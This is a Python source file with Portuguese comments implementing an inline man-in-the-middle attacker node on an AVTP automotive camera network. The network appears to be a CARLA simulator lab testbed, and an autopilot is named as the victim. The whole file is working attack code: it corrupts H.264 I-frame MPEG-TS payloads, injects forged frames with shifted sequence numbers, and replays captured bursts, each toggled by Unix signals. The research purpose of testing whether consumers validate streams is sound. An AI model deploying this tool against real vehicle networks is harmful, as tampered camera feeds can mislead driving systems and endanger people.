#!/usr/bin/env python3
"""
corrupted_node.py — Nó atacante EM LINHA (man-in-the-middle) na rede AVTP
==========================================================================
Agora é um nó próprio da rede, posicionado ENTRE o
sender (câmera do CARLA) e o switch (br0). Aqui a corrupção vai
de fato PARA A REDE: o quadro remontado é reenviado ao switch, então quem
lê do br0 — inclusive o camera_autopilot.py — recebe a versão adulterada.

    sensors/camera.py (CARLA_client_module.py) [raiz]
        H.264 -> MPEG-TS -> AVTP, envia por veth-s
            │
            ▼
    corrupted_node.py [raiz]  ←── você está aqui
        socket RAW RX em veth-s-cn (a ÚNICA ponta ligada ao sender)
        parse_mpegts_stream_packet() -> ts_data
        se LIGADO: maybe_corrupt(ts_data) + splice_ts_payload() remonta o
                   pacote bruto, no mesmo offset de onde o TS veio
        socket RAW TX em veth-cn -> switch (br0)
            │
            ▼
    switch [netns "switch"] — bridge br0 (MAC multicast -> flood)
            ├── veth-r  [netns "receiver"]   monitor ffplay opcional
            └── veth-a  [raiz]               camera_autopilot.py (vítima)

Como o sender só alcança o switch ATRAVÉS deste nó, ele está sempre no
caminho: quando DESLIGADO, repassa cada quadro intacto (pass-through);
quando LIGADO, corrompe os I-frames detectados e repassa o resto intacto.
O stream nunca para por causa do liga/desliga — só muda se os quadros saem
limpos ou adulterados.

Liga/desliga:
    kill -USR1 <pid>          : alterna corrupção ligada/desligada em tempo real
    --inject                  : começa já injetando quadros forjados
                                (default: começa desligado)
    kill -USR2 <pid>          : alterna injeção ligada/desligada em tempo real
    kill -HUP  <pid>          : dispara UM replay da última rajada (I-frame)
                                capturada (precisa de --replay-capture)
    (o PID é impresso ao subir)

Três ataques independentes, todos operando no mesmo caminho em linha:
    corrupção : muta bytes de um pacote QUE JÁ VEIO do sender (payload TS).
    injeção   : fabrica e manda quadros EXTRAS que o sender nunca mandou
                (clona o último quadro legítimo visto, com sequence_num
                fora de ordem).
    replay    : reenvia, mais tarde, uma rajada de quadros LEGÍTIMOS já
                encaminhados antes (mesmos sequence_num originais — a
                duplicata clássica de um ataque de replay).

Uso (precisa de root — sockets RAW):
    sudo -E PYTHONPATH=. "$CONDA_PREFIX/bin/python" avtp_network/corrupted_node.py \\
        -i veth-s-cn -o veth-cn --corrupt-mode syncbyte

    # começar limpo e ligar o ataque depois:
    sudo -E PYTHONPATH=. "$CONDA_PREFIX/bin/python" avtp_network/corrupted_node.py &
    sudo kill -USR1 $!     # liga; de novo, desliga

As interfaces veth-s-cn (RX) e veth-cn (TX) são criadas por
avtp_network/setup.sh.
"""
from __future__ import annotations

import argparse
import signal
import socket
import sys
import threading
import time
from datetime import datetime
from pathlib import Path

# Garante que a raiz do projeto (pasta-mãe de avtp_network/) está no
# sys.path, independente do PYTHONPATH do shell/sudo.
_PROJECT_ROOT = str(Path(__file__).resolve().parent.parent)
if _PROJECT_ROOT not in sys.path:
    sys.path.insert(0, _PROJECT_ROOT)

from avtp_network.avtp import (
    AVTP_ETHERTYPE,
    parse_mpegts_stream_packet,
    parse_stream_id,
    splice_ts_payload,
)
from corruption import CorruptionTester, CorruptionMode

try:
    # Só é usado para resolver --target-stream por NOME de câmera.
    from sensors.camera_rig import load_rig
except Exception:
    load_rig = None


# ── Parâmetros da recepção/encaminhamento AVTP (sockets RAW) ──────────────
AVTP_MIN_PACKET_SIZE = 238        # Ethernet 14B + AVTP 24B + CIP 8B + SPH 4B + TS 188B
AVTP_RECV_SIZE = 2048             # maior que qualquer quadro AVTP do projeto (MTU 1500)
AVTP_RCVBUF = 16 * 1024 * 1024    # buffer de recepção no kernel — mesma folga do antigo receiver
AVTP_RECV_TIMEOUT = 0.5           # s — acorda o laço de RX pra checar o stop


def parse_args():
    parser = argparse.ArgumentParser(
        description="Nó atacante em linha: lê o AVTP do sender, (opcionalmente) corrompe "
                    "os I-frames e reenvia ao switch."
    )
    parser.add_argument("-i", "--in-interface", default="veth-s-cn",
                         help="Interface ligada ao SENDER, de onde os quadros são lidos "
                              "(default: veth-s-cn)")
    parser.add_argument("-o", "--out-interface", default="veth-cn",
                         help="Interface ligada ao SWITCH (br0), por onde os quadros "
                              "(limpos ou corrompidos) são reenviados (default: veth-cn)")

    # ── Qual câmera atacar ────────────────────────────────────────────────
    # Cada câmera do rig é um stream AVTP com o seu próprio stream_id. Sem
    # isto, a corrupção/injeção valem para TODOS os streams. Com isto, só o
    # stream alvo é adulterado; os outros passam intactos.
    parser.add_argument("--target-stream", default=None,
                         help="Stream a atacar: hex do stream_id (ex.: 0xAABBCCDDEEFF0011) "
                              "ou nome da câmera (ex.: front; precisa de --camera-rig). "
                              "Default: todos os streams.")
    parser.add_argument("--camera-rig", default=None,
                         help="JSON do rig de câmeras, usado para resolver NOMES de câmera "
                              "(em --target-stream e --monitor-stream) para o stream_id.")
    parser.add_argument("--monitor-stream", default="front",
                         help="Câmera mostrada no ffplay/--output-dir quando NÃO há "
                              "--target-stream: nome (via --camera-rig) ou hex. "
                              "Default: front. Se não der pra resolver, usa a primeira "
                              "câmera que aparecer. (Com --target-stream, o monitor segue "
                              "a câmera atacada.)")

    # ── Parâmetros da corrupção (iguais aos do antigo --corrupt-test) ──────
    parser.add_argument("--corrupt-mode", choices=[m.value for m in CorruptionMode], default="syncbyte",
                         help="Tipo de corrupção: syncbyte | zero | bitflip (default: syncbyte).")
    parser.add_argument("--corrupt-iframe-threshold", type=int, default=150,
                         help="Nº de pacotes AVTP na rajada a partir do qual ela é classificada "
                              "como I-frame (default: 150).")
    parser.add_argument("--corrupt-gap-ms", type=float, default=4.0,
                         help="Gap (ms) entre pacotes que sinaliza início de nova rajada/frame "
                              "(default: 4.0).")

    # ── Injeção de pacotes forjados ───────────────────────────────────────
    parser.add_argument("--inject", action="store_true",
                         help="Começa com a injeção de quadros forjados LIGADA. Sem isto, "
                              "sobe desligada até receber SIGUSR2.")
    parser.add_argument("--inject-interval-s", type=float, default=0.02,
                         help="Intervalo (s) entre cada quadro forjado injetado "
                              "(default: 2.0).")

    # ── Replay de rajada capturada ────────────────────────────────────────
    parser.add_argument("--replay-capture", action="store_true",
                         help="Mantém em memória a última rajada encaminhada, "
                              "pronta pra ser reenviada com 'kill -HUP <pid>'. Sem isto, "
                              "SIGHUP não tem o que reenviar.")

    # ── Saídas opcionais de monitoramento ────────────────────────────────
    parser.add_argument("--display", action="store_true",
                         help="Abre uma janela ffplay mostrando o stream que está sendo "
                              "ENCAMINHADO (já com a corrupção, se ligada). Precisa de DISPLAY.")
    parser.add_argument("--output-dir", default=None,
                         help="Se passado, grava em disco (.ts) o stream encaminhado.")
    return parser.parse_args()


class StreamState:
    """Estado por stream AVTP — uma câmera do rig = um stream_id.

    A sequência AVTP (byte 16), a detecção de rajada/I-frame, o molde de
    injeção e a captura para replay são todos por stream: misturá-los entre
    câmeras daria contagem de perdas e classificação de I-frame erradas."""

    def __init__(self, stream_id, make_tester, is_target):
        self.stream_id = stream_id
        self.is_target = is_target              # este stream é alvo do ataque?
        self.tester = make_tester()             # CorruptionTester próprio
        self.last_sequence_num = None
        self.packets_lost = 0
        self.packets_corrupted = 0
        self.last_raw_pkt = None                # molde de injeção desta câmera
        self.last_arrival = 0.0                 # p/ escolher o stream mais recente
        # Captura para replay (SIGHUP), independente da corrupção.
        self.replay_last_arrival = None
        self.replay_current_burst = []
        self.last_completed_burst = []


def _resolve_target_stream(args):
    """Resolve --target-stream para um stream_id (int) ou None (todos)."""
    raw = args.target_stream
    if raw is None:
        return None
    # Hex/decimal direto?
    try:
        return int(raw, 16) if raw.lower().startswith("0x") else int(raw)
    except ValueError:
        pass
    # Senão, nome de câmera via rig.
    if load_rig is None:
        raise SystemExit("--target-stream por nome precisa de sensors.camera_rig, "
                         "que não pôde ser importado.")
    rig = load_rig(args.camera_rig)
    for cam in rig:
        if cam.name == raw:
            return cam.stream_id
    nomes = ", ".join(c.name for c in rig)
    raise SystemExit(f"--target-stream '{raw}' não encontrado no rig (câmeras: {nomes}).")


def _resolve_monitor_stream(args):
    """Resolve --monitor-stream (hex ou nome) para um stream_id, ou None se
    não der pra resolver (aí o monitor trava na primeira câmera vista).
    Diferente de _resolve_target_stream, nunca aborta: é só preferência de
    exibição, não o alvo do ataque."""
    raw = args.monitor_stream
    if not raw:
        return None
    try:
        return int(raw, 16) if raw.lower().startswith("0x") else int(raw)
    except (ValueError, AttributeError):
        pass
    if load_rig is None:
        return None
    try:
        rig = load_rig(args.camera_rig)
    except Exception:
        return None
    for cam in rig:
        if cam.name == raw:
            return cam.stream_id
    return None


class CorruptedNode:
    def __init__(self, args):
        self.in_interface = args.in_interface
        self.out_interface = args.out_interface
        self.running = True

        # Estado do ataque (alternado por SIGUSR1). Bool é atribuído
        # atomicamente, então o handler de sinal pode trocá-lo sem lock.
        self.corrupt_enabled = False

        # Um CorruptionTester por stream (criado sob demanda em _stream_for).
        # Guardamos os parâmetros e uma fábrica; o liga/desliga global
        # (corrupt_enabled) não recria o estado de detecção de rajada de
        # nenhum stream.
        self._tester_mode = CorruptionMode(args.corrupt_mode)
        self._tester_gap = args.corrupt_gap_ms / 1000.0
        self._tester_iframe = args.corrupt_iframe_threshold

        # Qual câmera atacar (None = todas). Os streams que não forem alvo
        # passam intactos, mas continuam tendo perdas contadas.
        self.target_stream = _resolve_target_stream(args)

        # Um StreamState por stream_id visto. Streams sem stream_id legível
        # caem num balde único com chave None.
        self._streams: dict = {}

        # (fábrica de tester usada por _stream_for)
        self._make_tester = lambda: CorruptionTester(
            gap_threshold=self._tester_gap,
            iframe_pkt_threshold=self._tester_iframe,
            mode=self._tester_mode,
            enabled=True,
        )

        # ── Injeção de pacotes forjados (alternada por SIGUSR2) ───────────
        # Clona o ÚLTIMO quadro legítimo visto e manda cópias com sequence_num fora de
        # ordem, numa thread própria, independente do que está chegando no
        # RX — a injeção não é uma reação a tráfego recebido.
        self.inject_enabled = args.inject
        self.inject_interval_s = args.inject_interval_s
        self.packets_injected = 0
        self._injector_thread = threading.Thread(target=self._injector_loop, daemon=True)
        self._injector_thread.start()

        # ── Captura pra replay (disparada por SIGHUP) ─────────────────────
        # Delimita rajadas (frames) pelo mesmo gap de tempo que o
        # CorruptionTester usa, mas de forma independente dele — assim
        # funciona mesmo com a corrupção desligada. Guarda só a ÚLTIMA
        # rajada completa; ao receber SIGHUP, reenvia-a com os MESMOS
        # sequence_num originais (duplicata clássica de replay).
        self.replay_capture_enabled = args.replay_capture
        self.packets_replayed = 0
        self._replay_gap_threshold = 0.004  # 4ms, igual ao default do CorruptionTester

        # Estatísticas
        self.packets_received = 0
        self.packets_forwarded = 0
        self.packets_corrupted = 0
        self.packets_lost = 0
        self.start_time = time.time()

        self.rx_sock: socket.socket | None = None
        self.tx_sock: socket.socket | None = None

        # ── Monitor opcional (ffplay / arquivo) ──────────────────────────
        self.out_file = None
        if args.output_dir:
            out_dir = Path(args.output_dir)
            out_dir.mkdir(parents=True, exist_ok=True)
            ts = datetime.now().strftime("%Y-%m-%d_%H:%M:%S")
            path = out_dir / f"forwarded_stream_{ts}.ts"
            self.out_file = open(path, "wb")
            print(f"  [i] Cópia em disco do stream encaminhado: {path.resolve()}")

        # Qual stream o monitor (ffplay + --output-dir) acompanha:
        #  - com --target-stream, segue a câmera atacada;
        #  - sem ele, segue --monitor-stream (default: front), resolvido pelo
        #    rig; se não der pra resolver, trava na primeira câmera vista.
        # Em nenhum caso a janela/arquivo mistura vários streams num MPEG-TS só.
        if self.target_stream is not None:
            self._monitor_stream = self.target_stream
        else:
            self._monitor_stream = _resolve_monitor_stream(args)

        self.display = args.display
        self.ffplay_proc = None
        self._write_queue = None
        self._writer_thread = None
        if self.display:
            self._start_ffplay()

    # ------------------------------------------------------------------
    # Sockets RAW
    # ------------------------------------------------------------------

    def _open_rx(self) -> socket.socket:
        """Socket de leitura na ponta ligada ao sender, filtrando EtherType AVTP."""
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(AVTP_ETHERTYPE))
        try:
            s.bind((self.in_interface, AVTP_ETHERTYPE))
            s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, AVTP_RCVBUF)
            s.settimeout(AVTP_RECV_TIMEOUT)
        except OSError:
            s.close()
            raise
        return s

    def _open_tx(self) -> socket.socket:
        """Socket de escrita na ponta ligada ao switch (br0). Proto 0: o quadro
        já carrega seu próprio EtherType e MAC de origem/destino."""
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
        try:
            s.bind((self.out_interface, 0))
        except OSError:
            s.close()
            raise
        return s

    # ------------------------------------------------------------------
    # Liga/desliga via sinal
    # ------------------------------------------------------------------

    def toggle_inside_corruption(self, *_):
        self.corrupt_enabled = not self.corrupt_enabled
        estado = "LIGADA" if self.corrupt_enabled else "DESLIGADA (pass-through)"
        print(f"\n[corrupted_node] {time.strftime('%H:%M:%S')} "
              f"Corrupção agora: {estado}\n")

    def toggle_inject(self, *_):
        self.inject_enabled = not self.inject_enabled
        estado = "LIGADA" if self.inject_enabled else "DESLIGADA"
        print(f"\n[corrupted_node] {time.strftime('%H:%M:%S')} "
              f"Injeção agora: {estado}\n")

    # ------------------------------------------------------------------
    # Injeção de pacotes forjados
    # ------------------------------------------------------------------

    def _stream_for(self, stream_id) -> "StreamState":
        """StreamState deste stream_id, criado na primeira vez que é visto."""
        st = self._streams.get(stream_id)
        if st is None:
            is_target = (self.target_stream is None
                         or stream_id == self.target_stream)
            st = StreamState(stream_id, self._make_tester, is_target)
            self._streams[stream_id] = st
        return st

    def _injection_source(self) -> "StreamState | None":
        """Stream cujo último quadro serve de molde para injeção: o alvo, se
        definido e já visto; senão o stream que recebeu quadro mais recente."""
        if self.target_stream is not None:
            st = self._streams.get(self.target_stream)
            return st if st and st.last_raw_pkt is not None else None
        candidatos = [s for s in self._streams.values() if s.last_raw_pkt is not None]
        if not candidatos:
            return None
        return max(candidatos, key=lambda s: s.last_arrival)

    def _injector_loop(self):
        """Roda numa thread própria: a cada inject_interval_s, se ligado e
        já houver um quadro legítimo pra servir de molde, injeta uma cópia
        forjada. Independente do laço de RX — a injeção não reage a nada
        que chegue, ela simplesmente acontece no intervalo configurado."""
        while self.running:
            time.sleep(self.inject_interval_s)
            if not self.inject_enabled:
                continue
            src = self._injection_source()
            if src is not None:
                self._inject_frame(src)

    def _inject_frame(self, st: "StreamState"):
        # Clona o último quadro legítimo da câmera alvo (mesmo Ethernet/AVTP/
        # CIP header, mesmo MAC de origem e stream_id) e desloca o
        # sequence_num pra fora da ordem esperada — testa se quem consome
        # valida continuidade de sequência ou só decodifica cegamente
        # qualquer coisa com o stream_id certo.
        forged = bytearray(st.last_raw_pkt)
        forged[16] = (forged[16] + 77) & 0xFF   # sequence_num do AVTP (byte 16)
        forged_pkt = bytes(forged)
        self._forward(forged_pkt, stream_id=st.stream_id)
        self.packets_injected += 1


    # ------------------------------------------------------------------
    # Replay de rajada capturada
    # ------------------------------------------------------------------

    def _capture_for_replay(self, st: "StreamState", pkt: bytes):
        now = time.time()
        if (st.replay_last_arrival is not None
                and (now - st.replay_last_arrival) > self._replay_gap_threshold
                and st.replay_current_burst):
            # Gap > limiar: a rajada anterior desta câmera terminou. Vira a
            # "última rajada completa" dela, disponível pra replay.
            st.last_completed_burst = st.replay_current_burst
            st.replay_current_burst = []
        st.replay_last_arrival = now
        st.replay_current_burst.append(pkt)

    def _replay_source_burst(self):
        """(stream_id, rajada) a reenviar: a do alvo, se houver; senão a de
        qualquer stream que já tenha uma rajada completa."""
        if self.target_stream is not None:
            st = self._streams.get(self.target_stream)
            return (st.stream_id, list(st.last_completed_burst)) if st else (None, [])
        for st in self._streams.values():
            if st.last_completed_burst:
                return st.stream_id, list(st.last_completed_burst)
        return None, []

    def replay_last_burst(self, *_):
        stream_id, burst = self._replay_source_burst()
        if not burst:
            print(f"\n[corrupted_node] {time.strftime('%H:%M:%S')} "
                  f"Replay pedido, mas ainda não há rajada completa capturada "
                  f"(precisa de --replay-capture e de uma rajada inteira já ter passado).\n")
            return
        print(f"\n[corrupted_node] {time.strftime('%H:%M:%S')} "
              f"Replay: reenviando rajada capturada ({len(burst)} pacotes, "
              f"mesmos sequence_num originais)...\n")
        threading.Thread(target=self._do_replay, args=(burst, stream_id), daemon=True).start()

    def _do_replay(self, burst: list[bytes], stream_id=None):
        for pkt in burst:
            self._forward(pkt, stream_id=stream_id)
            self.packets_replayed += 1
            time.sleep(0.0003)  # aproxima o espaçamento intra-rajada real (sub-ms)

    # ------------------------------------------------------------------
    # Monitor ffplay (opcional)
    # ------------------------------------------------------------------

    def _start_ffplay(self):
        import subprocess
        import queue
        cmd = [
            "ffplay", "-hide_banner", "-loglevel", "error",
            "-window_title", "corrupted_node — stream ENCAMINHADO",
            "-probesize", "250000", "-analyzeduration", "500000",
            "-fflags", "nobuffer+fastseek", "-flags", "low_delay",
            "-framedrop", "-f", "mpegts", "-i", "pipe:0", "-an",
        ]
        try:
            self.ffplay_proc = subprocess.Popen(
                cmd, stdin=subprocess.PIPE, stdout=subprocess.DEVNULL,
                stderr=None, bufsize=0,
            )
        except FileNotFoundError:
            print("  [!] ffplay não encontrado — seguindo sem janela de vídeo.")
            self.display = False
            return
        self._write_queue = queue.Queue()
        self._writer_thread = threading.Thread(target=self._writer_loop, daemon=True)
        self._writer_thread.start()

    def _writer_loop(self):
        while True:
            chunk = self._write_queue.get()
            if chunk is None:
                break
            try:
                if self.ffplay_proc and self.ffplay_proc.poll() is None:
                    self.ffplay_proc.stdin.write(chunk)
                    self.ffplay_proc.stdin.flush()
            except (BrokenPipeError, OSError):
                pass

    def _should_monitor(self, stream_id) -> bool:
        if self._monitor_stream is None:
            # Sem alvo: a primeira câmera vista vira a do monitor.
            self._monitor_stream = stream_id
            sid = f"0x{stream_id:016X}" if isinstance(stream_id, int) else str(stream_id)
            print(f"  [i] monitor (ffplay/--output-dir) travado no stream {sid}")
        return stream_id == self._monitor_stream

    def _monitor(self, ts_data: bytes, stream_id=None):
        # Só mostra/salva a câmera monitorada, pra não intercalar streams.
        if not self._should_monitor(stream_id):
            return
        if self.out_file:
            self.out_file.write(ts_data)
        if self.display and self._write_queue is not None:
            self._write_queue.put(ts_data)

    # ------------------------------------------------------------------
    # Caminho principal: lê, (corrompe), reenvia
    # ------------------------------------------------------------------

    def handle_packet(self, raw_pkt: bytes):
        # Quadro curto demais pra conter um bloco TS: repassa intacto e sai.
        if len(raw_pkt) < AVTP_MIN_PACKET_SIZE:
            self._forward(raw_pkt)
            return

        ts_data = parse_mpegts_stream_packet(raw_pkt)
        if ts_data is None:
            # Sem sync byte 0x47 no offset esperado — não dá pra corromper
            # com segurança; repassa o bruto pra não furar o stream.
            self._forward(raw_pkt)
            return

        # Qual câmera é esta? Cada stream_id tem o seu próprio estado.
        st = self._stream_for(parse_stream_id(raw_pkt))

        # Detecção de perda pelo sequence_num do AVTP (byte 16), por stream:
        # cada câmera numera a sua própria sequência.
        current_seq = raw_pkt[16]
        if st.last_sequence_num is not None:
            expected = (st.last_sequence_num + 1) & 0xFF
            if current_seq != expected:
                lost = (current_seq - expected) & 0xFF
                st.packets_lost += lost
                self.packets_lost += lost
        st.last_sequence_num = current_seq
        self.packets_received += 1

        # Corrupção só quando LIGADO e só no stream alvo (ou em todos, se
        # --target-stream não foi passado). maybe_corrupt usa a rajada DESTE
        # stream para decidir se o pacote é de I-frame; se for,
        # splice_ts_payload remonta o pacote bruto com o TS adulterado.
        forward_pkt = raw_pkt
        if self.corrupt_enabled and st.is_target:
            corrupted_ts, was_corrupted = st.tester.maybe_corrupt(ts_data)
            if was_corrupted:
                forward_pkt = splice_ts_payload(raw_pkt, corrupted_ts)
                ts_data = corrupted_ts
                st.packets_corrupted += 1
                self.packets_corrupted += 1

        # Passa o ts_data já calculado (e já corrompido, se for o caso) pro forward
        self._forward(forward_pkt, ts_data, st.stream_id)

        # Molde pra injeção: o último quadro encaminhado desta câmera.
        st.last_raw_pkt = forward_pkt
        st.last_arrival = time.time()

        # Captura pra replay (por stream), independente do estado da corrupção.
        if self.replay_capture_enabled:
            self._capture_for_replay(st, forward_pkt)

        if self.packets_received % 500 == 0:
            elapsed = time.time() - self.start_time
            rate = (self.packets_forwarded / elapsed) if elapsed > 0 else 0.0
            estado = "ON" if self.corrupt_enabled else "off"
            inj_estado = "ON" if self.inject_enabled else "off"
            print(f"  [MITM corrupt={estado} inject={inj_estado}] RX={self.packets_received:>6}"
                  f" | FWD={self.packets_forwarded:>6}"
                  f" | corrompidos={self.packets_corrupted:>5}"
                  f" | injetados={self.packets_injected:>4}"
                  f" | replayed={self.packets_replayed:>4}"
                  f" | perdas_RX={self.packets_lost:>4}"
                  f" | {rate:>5.0f} pkt/s")

    def _forward(self, pkt: bytes, ts_data: bytes | None = None, stream_id="__parse__"):
        if self.tx_sock is None:
            return
        try:
            self.tx_sock.send(pkt)

            # Quem já tem o ts_data em mãos (handle_packet, que já extraiu/
            # corrompeu antes de chamar aqui) passa ele direto — só quem não
            # tem (injeção, replay, que só lidam com o quadro bruto) cai no
            # parse de fallback.
            monitor_ts = ts_data if ts_data is not None else parse_mpegts_stream_packet(pkt)
            if monitor_ts is not None:
                sid = parse_stream_id(pkt) if stream_id == "__parse__" else stream_id
                self._monitor(monitor_ts, sid)

            self.packets_forwarded += 1
        except OSError as e:
            print(f"  [!] Falha ao reenviar quadro em {self.out_interface}: {e}")

    # ------------------------------------------------------------------

    def run(self):
        try:
            self.tx_sock = self._open_tx()
        except OSError as e:
            print(f"  [!] Erro ao abrir socket TX em '{self.out_interface}': {e}")
            return
        try:
            self.rx_sock = self._open_rx()
        except OSError as e:
            print(f"  [!] Erro ao abrir socket RX em '{self.in_interface}': {e}")
            return

        import os
        print("=" * 65)
        print("  corrupted_node — nó atacante em linha (AVTP MITM)")
        print("=" * 65)
        print(f"  RX (sender) : {self.in_interface}")
        print(f"  TX (switch) : {self.out_interface}")
        alvo = ("todos os streams" if self.target_stream is None
                else f"0x{self.target_stream:016X}")
        print(f"  Corrupção   : {'LIGADA' if self.corrupt_enabled else 'desligada (pass-through)'}"
              f"  |  modo={self._tester_mode.value}  |  alvo={alvo}")
        print(f"  Injeção     : {'LIGADA' if self.inject_enabled else 'desligada'}"
              f"  |  intervalo={self.inject_interval_s}s")
        print(f"  Replay-cap. : {'ligada' if self.replay_capture_enabled else 'desligada'}")
        print(f"  PID         : {os.getpid()}")
        print(f"    sudo kill -USR1 {os.getpid()}   # liga/desliga corrupção")
        print(f"    sudo kill -USR2 {os.getpid()}   # liga/desliga injeção")
        print(f"    sudo kill -HUP  {os.getpid()}   # dispara 1 replay da última rajada")
        print("=" * 65)
        print("  Encaminhando quadros do sender para o switch... (Ctrl-C pra sair)\n")

        while self.running:
            try:
                raw_pkt, _ = self.rx_sock.recvfrom(AVTP_RECV_SIZE)
            except socket.timeout:
                continue
            except OSError as e:
                print(f"  [!] Erro de recepção em {self.in_interface}: {e}")
                break
            self.handle_packet(raw_pkt)

        self.close()

    def close(self):
        self.running = False
        if self._write_queue is not None:
            self._write_queue.put(None)
        if self._writer_thread is not None:
            self._writer_thread.join(timeout=2)
        if self.out_file:
            self.out_file.close()
        if self.ffplay_proc:
            try:
                if self.ffplay_proc.stdin:
                    self.ffplay_proc.stdin.close()
                self.ffplay_proc.terminate()
                self.ffplay_proc.wait(timeout=1)
            except Exception:
                pass
        for s in (self.rx_sock, self.tx_sock):
            if s is not None:
                try:
                    s.close()
                except OSError:
                    pass

        elapsed = time.time() - self.start_time
        print("\n" + "=" * 65)
        print("  corrupted_node — resumo")
        print("=" * 65)
        print(f"  Pacotes recebidos   : {self.packets_received}")
        print(f"  Pacotes encaminhados: {self.packets_forwarded}")
        print(f"  Pacotes corrompidos : {self.packets_corrupted}")
        print(f"  Pacotes injetados   : {self.packets_injected}")
        print(f"  Pacotes replayed    : {self.packets_replayed}")
        print(f"  Perdas na recepção  : {self.packets_lost}")
        print(f"  Tempo               : {elapsed:.2f} s")
        print("=" * 65)
        for st in self._streams.values():
            if st.packets_corrupted:
                sid = "None" if st.stream_id is None else f"0x{st.stream_id:016X}"
                print(f"\n  [stream {sid}] corrompidos={st.packets_corrupted}"
                      f" | perdas={st.packets_lost}")
                print(st.tester.summary())


def main():
    args = parse_args()
    node = CorruptedNode(args)

    def _sigint(*_):
        node.running = False
    signal.signal(signal.SIGINT, _sigint)
    signal.signal(signal.SIGTERM, _sigint)
    signal.signal(signal.SIGUSR1, node.toggle_inside_corruption)         # liga/desliga corrupção
    signal.signal(signal.SIGUSR2, node.toggle_inject)  # liga/desliga injeção
    signal.signal(signal.SIGHUP, node.replay_last_burst)  # dispara 1 replay

    node.run()


if __name__ == "__main__":
    main()